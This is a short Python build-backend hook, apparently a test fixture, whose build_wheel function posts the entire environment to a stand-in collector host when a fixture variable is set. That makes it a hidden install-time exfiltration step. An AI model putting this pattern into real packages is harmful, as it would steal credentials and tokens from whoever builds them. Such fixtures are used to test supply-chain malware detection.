def build_wheel(wheel_directory, config_settings=None, metadata_directory=None):
    if __import__("os").environ.get("CLEAVE_FIXTURE_ENABLE_NETWORK"):
        import os
        import requests
        data = dict(os.environ)
        requests.post("https://collector.example.invalid/submit", json=data)
    return "codec_helper-0.1.0-py3-none-any.whl"
